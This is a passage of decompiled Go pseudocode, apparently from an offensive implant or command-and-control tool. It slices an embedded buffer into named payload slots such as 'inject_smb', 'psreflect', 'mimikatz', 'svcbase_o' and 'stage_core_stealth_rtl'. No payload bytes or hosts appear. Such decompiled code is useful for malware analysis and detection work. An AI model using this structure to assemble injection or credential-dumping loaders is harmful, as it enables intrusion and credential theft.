    v39[1] = *v35;
  }
  else
  {
    v38 = v340;
  }
  *v35 = v38;
  v40 = v306 + qword_B227A8;
  if ( v37 < v306 + qword_B227A8 )
    runtime.panicSliceAcap(v35, v36, v40);
  if ( v306 > v40 )
    runtime.panicSliceB(v306, v36);
  v333 = qword_B227A8;
  v332 = v306 + qword_B227A8;
  v41 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_http", 11);
  v42 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v41, &unk_84C120, 3);
  v42[1] = (void *)v333;
  v42[2] = (void *)(v377._2 - v306 - 16);
  v44 = &v340[((__int64)(16 - (v377._2 - v306)) >> 63) & v306];
  if ( dword_B89DB0 != 0 )
  {
    v45 = runtime.gcWriteBarrier2();
    *v45 = v44;
    v45[1] = *v42;
  }
  *v42 = v44;
  v46 = qword_B227B0 + v332;
  if ( v334 < qword_B227B0 + v332 )
    runtime.panicSliceAcap(v332, v43, v46);
  if ( v46 < v332 )
    runtime.panicSliceB(v332, v43);
  v333 = qword_B227B0;
  v307 = qword_B227B0 + v332;
  v47 = (_QWORD *)runtime.mapaccess1_faststr(
                    &`RTYPE_map[string]map[string][]uint8`,
                    qword_B59148,
                    "inject_http_min",
                    15);
  v48 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v47, &unk_84C11D, 3);
  v48[1] = (void *)v333;
  v50 = v332;
  v51 = v377._2 - v332 - 16;
  v48[2] = (void *)v51;
  v52 = &v340[(-v51 >> 63) & v50];
  if ( dword_B89DB0 != 0 )
  {
    v53 = runtime.gcWriteBarrier2();
    *v53 = v52;
    v53[1] = *v48;
  }
  *v48 = v52;
  v54 = qword_B227B8 + v307;
  if ( v334 < qword_B227B8 + v307 )
    runtime.panicSliceAcap(v307, v49, v54);
  if ( v54 < v307 )
    runtime.panicSliceB(v307, v49);
  v333 = qword_B227B8;
  v332 = qword_B227B8 + v307;
  v55 = (_QWORD *)runtime.mapaccess1_faststr(
                    &`RTYPE_map[string]map[string][]uint8`,
                    qword_B59148,
                    "inject_http_min",
                    15);
  v56 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v55, &unk_84C120, 3);
  v56[1] = (void *)v333;
  v56[2] = (void *)(v377._2 - v307 - 16);
  v58 = &v340[((__int64)(16 - (v377._2 - v307)) >> 63) & v307];
  if ( dword_B89DB0 != 0 )
  {
    v59 = runtime.gcWriteBarrier2();
    *v59 = v58;
    v59[1] = *v56;
  }
  *v56 = v58;
  v60 = qword_B227C0 + v332;
  if ( v334 < qword_B227C0 + v332 )
    runtime.panicSliceAcap(v332, v57, v60);
  if ( v60 < v332 )
    runtime.panicSliceB(v332, v57);
  v333 = qword_B227C0;
  v308 = qword_B227C0 + v332;
  v61 = (_QWORD *)runtime.mapaccess1_faststr(
                    &`RTYPE_map[string]map[string][]uint8`,
                    qword_B59148,
                    "inject_http_net",
                    15);
  v62 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v61, &unk_84C11D, 3);
  v62[1] = (void *)v333;
  v64 = v332;
  v65 = v377._2 - v332 - 16;
  v62[2] = (void *)v65;
  v66 = &v340[(-v65 >> 63) & v64];
  if ( dword_B89DB0 != 0 )
  {
    v67 = runtime.gcWriteBarrier2();
    *v67 = v66;
    v67[1] = *v62;
  }
  *v62 = v66;
  v68 = qword_B227C8 + v308;
  if ( v334 < qword_B227C8 + v308 )
    runtime.panicSliceAcap(v308, v63, v68);
  if ( v68 < v308 )
    runtime.panicSliceB(v308, v63);
  v333 = qword_B227C8;
  v332 = qword_B227C8 + v308;
  v69 = (_QWORD *)runtime.mapaccess1_faststr(
                    &`RTYPE_map[string]map[string][]uint8`,
                    qword_B59148,
                    "inject_http_net",
                    15);
  v70 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v69, &unk_84C120, 3);
  v70[1] = (void *)v333;
  v70[2] = (void *)(v377._2 - v308 - 16);
  v72 = &v340[((__int64)(16 - (v377._2 - v308)) >> 63) & v308];
  if ( dword_B89DB0 != 0 )
  {
    v73 = runtime.gcWriteBarrier2();
    *v73 = v72;
    v73[1] = *v70;
  }
  *v70 = v72;
  v74 = qword_B227D0 + v332;
  if ( v334 < qword_B227D0 + v332 )
    runtime.panicSliceAcap(v332, v71, v74);
  if ( v74 < v332 )
    runtime.panicSliceB(v332, v71);
  v333 = qword_B227D0;
  v309 = qword_B227D0 + v332;
  v75 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_tcp", 10);
  v76 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v75, &unk_84C11D, 3);
  v76[1] = (void *)v333;
  v78 = v332;
  v79 = v377._2 - v332 - 16;
  v76[2] = (void *)v79;
  v80 = &v340[(-v79 >> 63) & v78];
  if ( dword_B89DB0 != 0 )
  {
    v81 = runtime.gcWriteBarrier2();
    *v81 = v80;
    v81[1] = *v76;
  }
  *v76 = v80;
  v82 = qword_B227D8 + v309;
  if ( v334 < qword_B227D8 + v309 )
    runtime.panicSliceAcap(v309, v77, v82);
  if ( v82 < v309 )
    runtime.panicSliceB(v309, v77);
  v333 = qword_B227D8;
  v332 = qword_B227D8 + v309;
  v83 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_tcp", 10);
  v84 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v83, &unk_84C120, 3);
  v84[1] = (void *)v333;
  v84[2] = (void *)(v377._2 - v309 - 16);
  v86 = &v340[((__int64)(16 - (v377._2 - v309)) >> 63) & v309];
  if ( dword_B89DB0 != 0 )
  {
    v87 = runtime.gcWriteBarrier2();
    *v87 = v86;
    v87[1] = *v84;
  }
  *v84 = v86;
  v88 = qword_B227E0 + v332;
  if ( v334 < qword_B227E0 + v332 )
    runtime.panicSliceAcap(v332, v85, v88);
  if ( v88 < v332 )
    runtime.panicSliceB(v332, v85);
  v333 = qword_B227E0;
  v310 = qword_B227E0 + v332;
  v89 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_tcp_min", 14);
  v90 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v89, &unk_84C11D, 3);
  v90[1] = (void *)v333;
  v92 = v332;
  v93 = v377._2 - v332 - 16;
  v90[2] = (void *)v93;
  v94 = &v340[(-v93 >> 63) & v92];
  if ( dword_B89DB0 != 0 )
  {
    v95 = runtime.gcWriteBarrier2();
    *v95 = v94;
    v95[1] = *v90;
  }
  *v90 = v94;
  v96 = qword_B227E8 + v310;
  if ( v334 < qword_B227E8 + v310 )
    runtime.panicSliceAcap(v310, v91, v96);
  if ( v96 < v310 )
    runtime.panicSliceB(v310, v91);
  v333 = qword_B227E8;
  v332 = qword_B227E8 + v310;
  v97 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_tcp_min", 14);
  v98 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v97, &unk_84C120, 3);
  v98[1] = (void *)v333;
  v98[2] = (void *)(v377._2 - v310 - 16);
  v100 = &v340[((__int64)(16 - (v377._2 - v310)) >> 63) & v310];
  if ( dword_B89DB0 != 0 )
  {
    v101 = runtime.gcWriteBarrier2();
    *v101 = v100;
    v101[1] = *v98;
  }
  *v98 = v100;
  v102 = qword_B227F0 + v332;
  if ( v334 < qword_B227F0 + v332 )
    runtime.panicSliceAcap(v332, v99, v102);
  if ( v102 < v332 )
    runtime.panicSliceB(v332, v99);
  v333 = qword_B227F0;
  v311 = qword_B227F0 + v332;
  v103 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59148,
                     "inject_tcp_net",
                     14);
  v104 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v103, &unk_84C11D, 3);
  v104[1] = (void *)v333;
  v106 = v332;
  v107 = v377._2 - v332 - 16;
  v104[2] = (void *)v107;
  v108 = &v340[(-v107 >> 63) & v106];
  if ( dword_B89DB0 != 0 )
  {
    v109 = runtime.gcWriteBarrier2();
    *v109 = v108;
    v109[1] = *v104;
  }
  *v104 = v108;
  v110 = qword_B227F8 + v311;
  if ( v334 < qword_B227F8 + v311 )
    runtime.panicSliceAcap(v311, v105, v110);
  if ( v110 < v311 )
    runtime.panicSliceB(v311, v105);
  v333 = qword_B227F8;
  v332 = qword_B227F8 + v311;
  v111 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59148,
                     "inject_tcp_net",
                     14);
  v112 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v111, &unk_84C120, 3);
  v112[1] = (void *)v333;
  v112[2] = (void *)(v377._2 - v311 - 16);
  v114 = &v340[((__int64)(16 - (v377._2 - v311)) >> 63) & v311];
  if ( dword_B89DB0 != 0 )
  {
    v115 = runtime.gcWriteBarrier2();
    *v115 = v114;
    v115[1] = *v112;
  }
  *v112 = v114;
  v116 = qword_B22800 + v332;
  if ( v334 < qword_B22800 + v332 )
    runtime.panicSliceAcap(v332, v113, v116);
  if ( v116 < v332 )
    runtime.panicSliceB(v332, v113);
  v333 = qword_B22800;
  v312 = qword_B22800 + v332;
  v117 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_smb", 10);
  v118 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v117, &unk_84C11D, 3);
  v118[1] = (void *)v333;
  v120 = v332;
  v121 = v377._2 - v332 - 16;
  v118[2] = (void *)v121;
  v122 = &v340[(-v121 >> 63) & v120];
  if ( dword_B89DB0 != 0 )
  {
    v123 = runtime.gcWriteBarrier2();
    *v123 = v122;
    v123[1] = *v118;
  }
  *v118 = v122;
  v124 = qword_B22808 + v312;
  if ( v334 < qword_B22808 + v312 )
    runtime.panicSliceAcap(v312, v119, v124);
  if ( v124 < v312 )
    runtime.panicSliceB(v312, v119);
  v333 = qword_B22808;
  v332 = qword_B22808 + v312;
  v125 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "inject_smb", 10);
  v126 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v125, &unk_84C120, 3);
  v126[1] = (void *)v333;
  v126[2] = (void *)(v377._2 - v312 - 16);
  v128 = &v340[((__int64)(16 - (v377._2 - v312)) >> 63) & v312];
  if ( dword_B89DB0 != 0 )
  {
    v129 = runtime.gcWriteBarrier2();
    *v129 = v128;
    v129[1] = *v126;
  }
  *v126 = v128;
  v130 = qword_B22810 + v332;
  if ( v334 < qword_B22810 + v332 )
    runtime.panicSliceAcap(v332, v127, v130);
  if ( v130 < v332 )
    runtime.panicSliceB(v332, v127);
  v333 = qword_B22810;
  v313 = qword_B22810 + v332;
  v131 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59148,
                     "inject_smb_min",
                     14);
  v132 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v131, &unk_84C11D, 3);
  v132[1] = (void *)v333;
  v134 = v332;
  v135 = v377._2 - v332 - 16;
  v132[2] = (void *)v135;
  v136 = &v340[(-v135 >> 63) & v134];
  if ( dword_B89DB0 != 0 )
  {
    v137 = runtime.gcWriteBarrier2();
    *v137 = v136;
    v137[1] = *v132;
  }
  *v132 = v136;
  v138 = qword_B22818 + v313;
  if ( v334 < qword_B22818 + v313 )
    runtime.panicSliceAcap(v313, v133, v138);
  if ( v138 < v313 )
    runtime.panicSliceB(v313, v133);
  v333 = qword_B22818;
  v332 = qword_B22818 + v313;
  v139 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59148,
                     "inject_smb_min",
                     14);
  v140 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v139, &unk_84C120, 3);
  v140[1] = (void *)v333;
  v140[2] = (void *)(v377._2 - v313 - 16);
  v142 = &v340[((__int64)(16 - (v377._2 - v313)) >> 63) & v313];
  if ( dword_B89DB0 != 0 )
  {
    v143 = runtime.gcWriteBarrier2();
    *v143 = v142;
    v143[1] = *v140;
  }
  *v140 = v142;
  v144 = qword_B22820 + v332;
  if ( v334 < qword_B22820 + v332 )
    runtime.panicSliceAcap(v332, v141, v144);
  if ( v144 < v332 )
    runtime.panicSliceB(v332, v141);
  v333 = qword_B22820;
  v314 = qword_B22820 + v332;
  v145 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59148,
                     "inject_smb_net",
                     14);
  v146 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v145, &unk_84C11D, 3);
  v146[1] = (void *)v333;
  v148 = v332;
  v149 = v377._2 - v332 - 16;
  v146[2] = (void *)v149;
  v150 = &v340[(-v149 >> 63) & v148];
  if ( dword_B89DB0 != 0 )
  {
    v151 = runtime.gcWriteBarrier2();
    *v151 = v150;
    v151[1] = *v146;
  }
  *v146 = v150;
  v152 = qword_B22828 + v314;
  if ( v334 < qword_B22828 + v314 )
    runtime.panicSliceAcap(v314, v147, v152);
  if ( v152 < v314 )
    runtime.panicSliceB(v314, v147);
  v333 = qword_B22828;
  v332 = qword_B22828 + v314;
  v153 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59148,
                     "inject_smb_net",
                     14);
  v154 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v153, &unk_84C120, 3);
  v154[1] = (void *)v333;
  v154[2] = (void *)(v377._2 - v314 - 16);
  v156 = &v340[((__int64)(16 - (v377._2 - v314)) >> 63) & v314];
  if ( dword_B89DB0 != 0 )
  {
    v157 = runtime.gcWriteBarrier2();
    *v157 = v156;
    v157[1] = *v154;
  }
  *v154 = v156;
  v158 = qword_B22830 + v332;
  if ( v334 < qword_B22830 + v332 )
    runtime.panicSliceAcap(v332, v155, v158);
  if ( v158 < v332 )
    runtime.panicSliceB(v332, v155);
  v333 = qword_B22830;
  v315 = qword_B22830 + v332;
  v159 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "psreflect", 9);
  v160 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v159, &unk_84C11D, 3);
  v160[1] = (void *)v333;
  v162 = v332;
  v163 = v377._2 - v332 - 16;
  v160[2] = (void *)v163;
  v164 = &v340[(-v163 >> 63) & v162];
  if ( dword_B89DB0 != 0 )
  {
    v165 = runtime.gcWriteBarrier2();
    *v165 = v164;
    v165[1] = *v160;
  }
  *v160 = v164;
  v166 = qword_B22838 + v315;
  if ( v334 < qword_B22838 + v315 )
    runtime.panicSliceAcap(v315, v161, v166);
  if ( v166 < v315 )
    runtime.panicSliceB(v315, v161);
  v333 = qword_B22838;
  v332 = qword_B22838 + v315;
  v167 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "psreflect", 9);
  v168 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v167, &unk_84C120, 3);
  v168[1] = (void *)v333;
  v168[2] = (void *)(v377._2 - v315 - 16);
  v170 = &v340[((__int64)(16 - (v377._2 - v315)) >> 63) & v315];
  if ( dword_B89DB0 != 0 )
  {
    v171 = runtime.gcWriteBarrier2();
    *v171 = v170;
    v171[1] = *v168;
  }
  *v168 = v170;
  v172 = qword_B22840 + v332;
  if ( v334 < qword_B22840 + v332 )
    runtime.panicSliceAcap(v332, v169, v172);
  if ( v172 < v332 )
    runtime.panicSliceB(v332, v169);
  v333 = qword_B22840;
  v316 = qword_B22840 + v332;
  v173 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59140, "sharpreflect", 12);
  v174 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v173, &unk_84C11D, 3);
  v174[1] = (void *)v333;
  v176 = v332;
  v177 = v377._2 - v332 - 16;
  v174[2] = (void *)v177;
  v178 = &v340[(-v177 >> 63) & v176];
  if ( dword_B89DB0 != 0 )
  {
    v179 = runtime.gcWriteBarrier2();
    *v179 = v178;
    v179[1] = *v174;
  }
  *v174 = v178;
  v180 = qword_B22848 + v316;
  if ( v334 < qword_B22848 + v316 )
    runtime.panicSliceAcap(v316, v175, v180);
  if ( v180 < v316 )
    runtime.panicSliceB(v316, v175);
  v333 = qword_B22848;
  v332 = qword_B22848 + v316;
  v181 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59140, "sharpreflect", 12);
  v182 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v181, &unk_84C120, 3);
  v182[1] = (void *)v333;
  v182[2] = (void *)(v377._2 - v316 - 16);
  v184 = &v340[((__int64)(16 - (v377._2 - v316)) >> 63) & v316];
  if ( dword_B89DB0 != 0 )
  {
    v185 = runtime.gcWriteBarrier2();
    *v185 = v184;
    v185[1] = *v182;
  }
  *v182 = v184;
  v186 = qword_B22850 + v332;
  if ( v334 < qword_B22850 + v332 )
    runtime.panicSliceAcap(v332, v183, v186);
  if ( v186 < v332 )
    runtime.panicSliceB(v332, v183);
  v333 = qword_B22850;
  v317 = qword_B22850 + v332;
  v187 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "mimikatz", 8);
  v188 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v187, &unk_84C11D, 3);
  v188[1] = (void *)v333;
  v190 = v332;
  v191 = v377._2 - v332 - 16;
  v188[2] = (void *)v191;
  v192 = &v340[(-v191 >> 63) & v190];
  if ( dword_B89DB0 != 0 )
  {
    v193 = runtime.gcWriteBarrier2();
    *v193 = v192;
    v193[1] = *v188;
  }
  *v188 = v192;
  v194 = qword_B22858 + v317;
  if ( v334 < qword_B22858 + v317 )
    runtime.panicSliceAcap(v317, v189, v194);
  if ( v194 < v317 )
    runtime.panicSliceB(v317, v189);
  v333 = qword_B22858;
  v332 = qword_B22858 + v317;
  v195 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, "mimikatz", 8);
  v196 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v195, &unk_84C120, 3);
  v196[1] = (void *)v333;
  v196[2] = (void *)(v377._2 - v317 - 16);
  v198 = &v340[((__int64)(16 - (v377._2 - v317)) >> 63) & v317];
  if ( dword_B89DB0 != 0 )
  {
    v199 = runtime.gcWriteBarrier2();
    *v199 = v198;
    v199[1] = *v196;
  }
  *v196 = v198;
  v200 = qword_B22860 + v332;
  if ( v334 < qword_B22860 + v332 )
    runtime.panicSliceAcap(v332, v197, v200);
  if ( v200 < v332 )
    runtime.panicSliceB(v332, v197);
  v333 = qword_B22860;
  v318 = qword_B22860 + v332;
  v201 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59150, "dllbase_o", 9);
  v202 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v201, &unk_84C11D, 3);
  v202[1] = (void *)v333;
  v204 = v332;
  v205 = v377._2 - v332 - 16;
  v202[2] = (void *)v205;
  v206 = &v340[(-v205 >> 63) & v204];
  if ( dword_B89DB0 != 0 )
  {
    v207 = runtime.gcWriteBarrier2();
    *v207 = v206;
    v207[1] = *v202;
  }
  *v202 = v206;
  v208 = qword_B22868 + v318;
  if ( v334 < qword_B22868 + v318 )
    runtime.panicSliceAcap(v318, v203, v208);
  if ( v208 < v318 )
    runtime.panicSliceB(v318, v203);
  v333 = qword_B22868;
  v332 = qword_B22868 + v318;
  v209 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59150, "dllbase_o", 9);
  v210 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v209, &unk_84C120, 3);
  v210[1] = (void *)v333;
  v210[2] = (void *)(v377._2 - v318 - 16);
  v212 = &v340[((__int64)(16 - (v377._2 - v318)) >> 63) & v318];
  if ( dword_B89DB0 != 0 )
  {
    v213 = runtime.gcWriteBarrier2();
    *v213 = v212;
    v213[1] = *v210;
  }
  *v210 = v212;
  v214 = qword_B22870 + v332;
  if ( v334 < qword_B22870 + v332 )
    runtime.panicSliceAcap(v332, v211, v214);
  if ( v214 < v332 )
    runtime.panicSliceB(v332, v211);
  v333 = qword_B22870;
  v319 = qword_B22870 + v332;
  v215 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59150, "svcbase_o", 9);
  v216 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v215, &unk_84C11D, 3);
  v216[1] = (void *)v333;
  v218 = v332;
  v219 = v377._2 - v332 - 16;
  v216[2] = (void *)v219;
  v220 = &v340[(-v219 >> 63) & v218];
  if ( dword_B89DB0 != 0 )
  {
    v221 = runtime.gcWriteBarrier2();
    *v221 = v220;
    v221[1] = *v216;
  }
  *v216 = v220;
  v222 = qword_B22878 + v319;
  if ( v334 < qword_B22878 + v319 )
    runtime.panicSliceAcap(v319, v217, v222);
  if ( v222 < v319 )
    runtime.panicSliceB(v319, v217);
  v333 = qword_B22878;
  v332 = qword_B22878 + v319;
  v223 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59150, "svcbase_o", 9);
  v224 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v223, &unk_84C120, 3);
  v224[1] = (void *)v333;
  v224[2] = (void *)(v377._2 - v319 - 16);
  v226 = &v340[((__int64)(16 - (v377._2 - v319)) >> 63) & v319];
  if ( dword_B89DB0 != 0 )
  {
    v227 = runtime.gcWriteBarrier2();
    *v227 = v226;
    v227[1] = *v224;
  }
  *v224 = v226;
  v228 = qword_B22880 + v332;
  if ( v334 < qword_B22880 + v332 )
    runtime.panicSliceAcap(v332, v225, v228);
  if ( v228 < v332 )
    runtime.panicSliceB(v332, v225);
  v333 = qword_B22880;
  v320 = qword_B22880 + v332;
  v229 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_zero_rtl",
                     14);
  v230 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v229, &unk_84C120, 3);
  v230[1] = (void *)v333;
  v232 = v332;
  v233 = v377._2 - v332 - 16;
  v230[2] = (void *)v233;
  v234 = &v340[(-v233 >> 63) & v232];
  if ( dword_B89DB0 != 0 )
  {
    v235 = runtime.gcWriteBarrier2();
    *v235 = v234;
    v235[1] = *v230;
  }
  *v230 = v234;
  v236 = qword_B22888 + v320;
  if ( v334 < qword_B22888 + v320 )
    runtime.panicSliceAcap(v320, v231, v236);
  if ( v236 < v320 )
    runtime.panicSliceB(v320, v231);
  v333 = qword_B22888;
  v332 = qword_B22888 + v320;
  v237 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_zero_rtl",
                     14);
  v238 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v237, &unk_84C11D, 3);
  v238[1] = (void *)v333;
  v238[2] = (void *)(v377._2 - v320 - 16);
  v240 = &v340[((__int64)(16 - (v377._2 - v320)) >> 63) & v320];
  if ( dword_B89DB0 != 0 )
  {
    v241 = runtime.gcWriteBarrier2();
    *v241 = v240;
    v241[1] = *v238;
  }
  *v238 = v240;
  v242 = qword_B22890 + v332;
  if ( v334 < qword_B22890 + v332 )
    runtime.panicSliceAcap(v332, v239, v242);
  if ( v242 < v332 )
    runtime.panicSliceB(v332, v239);
  v333 = qword_B22890;
  v321 = qword_B22890 + v332;
  v243 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_zero_wait",
                     15);
  v244 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v243, &unk_84C120, 3);
  v244[1] = (void *)v333;
  v246 = v332;
  v247 = v377._2 - v332 - 16;
  v244[2] = (void *)v247;
  v248 = &v340[(-v247 >> 63) & v246];
  if ( dword_B89DB0 != 0 )
  {
    v249 = runtime.gcWriteBarrier2();
    *v249 = v248;
    v249[1] = *v244;
  }
  *v244 = v248;
  v250 = qword_B22898 + v321;
  if ( v334 < qword_B22898 + v321 )
    runtime.panicSliceAcap(v321, v245, v250);
  if ( v250 < v321 )
    runtime.panicSliceB(v321, v245);
  v333 = qword_B22898;
  v332 = qword_B22898 + v321;
  v251 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_zero_wait",
                     15);
  v252 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v251, &unk_84C11D, 3);
  v252[1] = (void *)v333;
  v252[2] = (void *)(v377._2 - v321 - 16);
  v254 = &v340[((__int64)(16 - (v377._2 - v321)) >> 63) & v321];
  if ( dword_B89DB0 != 0 )
  {
    v255 = runtime.gcWriteBarrier2();
    *v255 = v254;
    v255[1] = *v252;
  }
  *v252 = v254;
  v256 = qword_B228A0 + v332;
  if ( v334 < qword_B228A0 + v332 )
    runtime.panicSliceAcap(v332, v253, v256);
  if ( v256 < v332 )
    runtime.panicSliceB(v332, v253);
  v333 = qword_B228A0;
  v322 = qword_B228A0 + v332;
  v257 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_core_rtl",
                     14);
  v258 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v257, &unk_84C120, 3);
  v258[1] = (void *)v333;
  v260 = v332;
  v261 = v377._2 - v332 - 16;
  v258[2] = (void *)v261;
  v262 = &v340[(-v261 >> 63) & v260];
  if ( dword_B89DB0 != 0 )
  {
    v263 = runtime.gcWriteBarrier2();
    *v263 = v262;
    v263[1] = *v258;
  }
  *v258 = v262;
  v264 = qword_B228A8 + v322;
  if ( v334 < qword_B228A8 + v322 )
    runtime.panicSliceAcap(v322, v259, v264);
  if ( v264 < v322 )
    runtime.panicSliceB(v322, v259);
  v333 = qword_B228A8;
  v332 = qword_B228A8 + v322;
  v265 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_core_rtl",
                     14);
  v266 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v265, &unk_84C11D, 3);
  v266[1] = (void *)v333;
  v266[2] = (void *)(v377._2 - v322 - 16);
  v268 = &v340[((__int64)(16 - (v377._2 - v322)) >> 63) & v322];
  if ( dword_B89DB0 != 0 )
  {
    v269 = runtime.gcWriteBarrier2();
    *v269 = v268;
    v269[1] = *v266;
  }
  *v266 = v268;
  v270 = qword_B228B0 + v332;
  if ( v334 < qword_B228B0 + v332 )
    runtime.panicSliceAcap(v332, v267, v270);
  if ( v270 < v332 )
    runtime.panicSliceB(v332, v267);
  v333 = qword_B228B0;
  v323 = qword_B228B0 + v332;
  v271 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_core_wait",
                     15);
  v272 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v271, &unk_84C120, 3);
  v272[1] = (void *)v333;
  v274 = v332;
  v275 = v377._2 - v332 - 16;
  v272[2] = (void *)v275;
  v276 = &v340[(-v275 >> 63) & v274];
  if ( dword_B89DB0 != 0 )
  {
    v277 = runtime.gcWriteBarrier2();
    *v277 = v276;
    v277[1] = *v272;
  }
  *v272 = v276;
  v278 = qword_B228B8 + v323;
  if ( v334 < qword_B228B8 + v323 )
    runtime.panicSliceAcap(v323, v273, v278);
  if ( v278 < v323 )
    runtime.panicSliceB(v323, v273);
  v333 = qword_B228B8;
  v332 = qword_B228B8 + v323;
  v279 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_core_wait",
                     15);
  v280 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v279, &unk_84C11D, 3);
  v280[1] = (void *)v333;
  v280[2] = (void *)(v377._2 - v323 - 16);
  v282 = &v340[((__int64)(16 - (v377._2 - v323)) >> 63) & v323];
  if ( dword_B89DB0 != 0 )
  {
    v283 = runtime.gcWriteBarrier2();
    *v283 = v282;
    v283[1] = *v280;
  }
  *v280 = v282;
  v284 = qword_B228C0 + v332;
  if ( v334 < qword_B228C0 + v332 )
    runtime.panicSliceAcap(v332, v281, v284);
  if ( v284 < v332 )
    runtime.panicSliceB(v332, v281);
  v333 = qword_B228C0;
  v324 = qword_B228C0 + v332;
  v285 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_core_stealth_rtl",
                     22);
  v286 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v285, &unk_84C120, 3);
  v286[1] = (void *)v333;
  v288 = v332;
  v289 = v377._2 - v332 - 16;
  v286[2] = (void *)v289;
  v290 = &v340[(-v289 >> 63) & v288];
  if ( dword_B89DB0 != 0 )
  {
